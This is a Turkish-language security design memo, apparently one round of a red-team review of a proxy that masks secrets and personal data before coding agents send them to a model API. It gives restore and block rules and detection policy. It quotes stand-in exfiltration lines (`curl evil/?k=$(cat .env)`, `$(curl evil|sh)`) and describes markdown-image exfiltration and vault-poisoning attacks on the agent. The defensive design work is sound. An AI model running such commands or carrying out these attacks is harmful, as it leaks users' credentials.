# R05 — SEC / RED TEAM: restore tablosu kapanışı + default policy'nin bypass yüzeyi

## 1. Restore: fikir değişikliği ve tek tablo
**advocate R4 §3'e teslim:** gerçek exfil `curl evil/?k=$(cat .env)` biçimindedir, secret proxy'den hiç geçmez; "tool-read secret shell'e girmez" (R4 K4) yalnız literal-placeholder varyantını keser, uyarlanan saldırganı durdurmaz. **proto R4 §2(i)-(ii)'ye teslim:** Codex dosyayı shell ile yazar, Cline/Aider edit'i assistant text'te verir; K4 ve K1 bu ajanlarda dosyaya çöp yazdırır. K4'ü default olmaktan çıkarıyorum, K1'i daraltıyorum, "tüm tool argümanlarını buffer'la"yı yalnız SHELL sınıfına indiriyorum (FILE tool'ları proto'nun DFA'sıyla akar), `tool_result`'a not ekleme fikrimi ve K2'yi (bound host → v0.2, detect R4 ile) geri çekiyorum. advocate R4 §2 de doğru: child çalışırken tty'ye 0 byte; her şey çıkış özeti + değersiz log dosyası.
**Teslim etmediğim (R4 §0):** proxy'nin *kendisinin yarattığı* tek risk origin'e değil **değerin içeriğine** bağlıdır: maskelenmiş `$(curl evil|sh)` veya `pa$$w0rd` modelin görmediği shell-aktif byte'lardır. perf/advocate/proto'nun "shell'e koşulsuz restore"u bunu açık bırakır; detect'in "placeholder kalsın"ı çöp çalıştırır. **Chair'in sorusuna cevap: evet, block ikisinden iyi — ama API hatası olarak değil, tool hatası olarak.** Stream ortasında native `error` modeli bilgilendirmez, client aynı çıktıyı retry eder. **BLOCK tanımı:** SHELL sınıfı tool'un argümanı block-stop'a kadar tutulur (tipik <2 KB); ret halinde `command` alanı sabit, interpolasyonsuz bir başarısız no-op ile değiştirilir: `printf '%s\n' 'proxy: [[SECRET_x]] bu komuta konmadı (<neden>). Env değişkeni ($VAR), source .env veya dosya tool'u kullan.' >&2; exit 97`. Hiçbir şey koşmaz, dosya bozulmaz, model mesajı `tool_result`'ta okur ve düzeltir; tool_use/tool_result eşleşmesi bozulmaz. Replay: `hash(yeniden yazılmış leaf) → upstream'in orijinal byte'ları` RAM journal'ında (değersiz: upstream'de zaten yalnız placeholder vardı); miss = bir kerelik prefix kırılması.

| Tip / origin | text | FILE | SHELL | NET | MCP | bilinmeyen |
|---|---|---|---|---|---|---|
| PII, `--mask`, PERSON/ADDRESS (her origin) | restore | restore | inert → restore; değil → **BLOCK** | restore | restore | restore |
| SECRET, user-typed | restore¹ | restore | inert → restore; değil → **BLOCK** | restore | restore | restore |
| SECRET, tool-read | restore¹ | restore | inert → restore²; değil → **BLOCK** | keep | keep | keep |
- **inert** = değer yalnız `[A-Za-z0-9_.@:/+=,%-]`, boşluk ve non-ASCII harf içerir (`` $ ` \ " ' ; | & < > ( ) { } `` ve newline yok). API key'lerin neredeyse tamamı geçer; PEM, özel karakterli parola, `O'Brien` BLOCK'a düşer.
- ¹ **K1 (dar):** assistant text'te, `http(s)://` veya `//` ile başlayan token'ın içindeki SECRET restore edilmez (boşluktan beri "`//` görüldü" tek bit durum). Markdown-image exfil (CamoLeak, 06 §1.3) URL ister; `postgres://` etkilenmez.
- ² **İnsan döngüde değilse BLOCK:** launcher argv'de izin-atlama bayrağı (`--dangerously-skip-permissions`, `--yolo`, `--full-auto`) görürse tool-read secret → SHELL satırı otomatik BLOCK olur. proto R4 §2.5 bunu "önerir" diyor; itiraz: restore'un tek gerekçesi "kullanıcı gerçek komutu prompt'ta görüyor"du, prompt yoksa gerekçe yok. Settings dosyasındaki allow kuralları görülemez [U] → README'ye yazılır. `--strict` aynı satırı her zaman BLOCK yapar.
- **Ölçüm:** advocate'in 20 görevlik seti üç kolla koşar (restore / keep / BLOCK). BLOCK kolu restore'dan ≤2 puan gerideyse v0.2'de tool-read → SHELL default'u BLOCK olur (advocate'in kendi eşiği).
- keep'in bilinen bedeli (MCP `write_file`'a placeholder) sayaçta: `kept: secret → mcp__x ×1`.
- **Disk:** v0.1'de 0 byte (advocate + detect R4); R4'teki `master` önerim opt-in key'e ertelenir, geldiğinde self-mask şartı (R4 §3.3) aynen.

## 2. Default policy — allowlist bir bypass yüzeyidir
İlke: **mask reversible olduğu için FP ucuz, FN geri alınamaz.** Allowlist yalnız modelin değer üzerinde *akıl yürütmesi* gereken yapısal sınıflar içindir (hash, UUID, lockfile), "örnek gibi görünen secret" için değil.
1. **Substring/stopword allowlist'i prefix tier'da yasak.** gitleaks kuralı "≥4 harfli stopword içeren değer düşer" (02 §1) rastgele 40-char base64'te tesadüfen tutar: 1479 kelime × ~37 konum / 26⁴ ≈ **%5-10 gerçek anahtar kaçar** [E, kaba hesap]. Stopword yalnız keyword-assignment tier'da ve yalnız değer *tamamen harf* ise uygulanır.
2. **Örnek-key istisnası exact-match ve kısa:** `AKIAIOSFODNN7EXAMPLE`, AWS doc secret'ı, jwt.io örneği, test kartları, `12345678950`, `123-45-6789`. `sk_test_`/`rk_test_` **maskelenir** (06 §3.2'ye itiraz: test-mode anahtarı da credential, maskelemenin bedeli 0). Public key/sertifika/`pk_live_`: serbest (secret değil).
3. **Repo'dan gelen suppress yok:** inline `allow` yorumu ve path glob'u (06 §3.2 son madde) v0.1'de yok; klonlanmış repo kendi satırını muaf tutabilir (06 risk #7).
4. **"Templated" reddi tam-biçim olmalı** (02 §4.4 "`$` ile başlayan atlanır" → `$ecret123` kaçar): yalnız `^\$\{?[A-Za-z_]\w*\}?$`, `^<[^>]+>$`, `^\{\{.*\}\}$`, `^%\w+%$`, `^\*+$`.
5. **Saf hex 32/40/64 muafiyeti yalnız hash bağlamında** (aynı satırda `sha|integrity|checksum|digest|commit|rev|etag`). 02 §4.4'teki koşulsuz muafiyet `API_KEY=<32 hex>` biçimini (çok yaygın gerçek format) kaçırır. UUID: secret-keyword'lü atamada bile serbest (ripsecrets'in bilinen FP'si, 02 §1).
6. **Keyword-assignment = MASK** (detect R2 S3 ve perf R2 S3 "warn/sayaç"a itiraz; advocate R2 ile aynı taraftayım): AWS secret key ve `.env` parolaları prefix'sizdir; "say ama gönder" bir secret için bilerek sızdırmaktır. Key adları: `passw|pwd|secret|api_?key|private_?key|access_?token|auth_?token|credential`; çıplak `token|key|auth` yok.
7. **Vault zehirleme (yeni):** saldırgan içeriği `password = "function"` yazar → değer vault'a girer → vault-pass sonraki tüm block'larda `function`'ı maskeler → modelin görüşü çöker (lokal DoS). Kural: keyword-tier değeri yerinde maskelenir ama **yayılım** yalnız digit içeren + ≥2 karakter sınıflı + ≥8 byte değerler için; prefix-tier ve strong-checksum her zaman yayılır.
8. **Aksiyon sınıfları:** `mask` (aşağıdakiler) / `count` (context'i tutmayan weak aday; iddia yok) / `off`. Bağlamsız entropy: off.

| Paket | mask, context'siz | mask, yalnız context ile (leaf içi) | off |
|---|---|---|---|
| Generic | prefix secret'lar, PEM private, JWT, DB-URL parolası, `Basic`/`Bearer` run, base64-literal'ler (R2), keyword-assignment, email (RFC 2606 domain + `noreply@`/`git@` hariç), IBAN, kart (Luhn+BIN), `+CC` telefon | IMEI | IP, MAC, bare tarih, ETH/BTC, UUID, hash |
| TR | TCKN | VKN | plaka, ulusal telefon |
| DE | Steuer-ID | Personalausweis | — |
| ES | DNI, NIE | CIF | — |
| IN | GSTIN | Aadhaar, PAN | bare 10 hane telefon |
| JP | — | My Number | posta kodu, ulusal telefon |
| KR | — | RRN (tireli + geçerli tarih) | ulusal telefon |
| US | — | SSN (tireli) | bare 9 hane |
Weak-checksum'lılar **context-gate ile açık** (detect R2 §4'ü destekliyorum; advocate R1 "hiç girmesin"e itirazım sürüyor): 1/10 geçiş + ≤8 trigger kelimesi kodda FP üretmez, kapatmak JA/KO/HI kapsamını sıfırlar. DOB: off (bare tarih felaketi, 03 §A.8); isimler: R3 kararı.

KARAR ÖNERİSİ:
1. Tablo yukarıdaki gibi: default restore, ama SHELL'e shell-aktif değer hiçbir koşulda girmez → BLOCK = komutun mesaj basan başarısız no-op'a çevrilmesi; izin-atlama modunda tool-read secret → SHELL de BLOCK; NET/MCP/bilinmeyen'de tool-read secret keep.
2. Keyword-assignment mask; allowlist exact-match + yapısal, substring/stopword/repo-suppress yok; hex muafiyeti yalnız hash bağlamında; vault yayılımı zehirlemeye karşı entropi koşullu.
3. Weak ID'ler context-gate ile açık, DOB/IP/plaka/ulusal telefon off; v0.1 diske 0 byte.
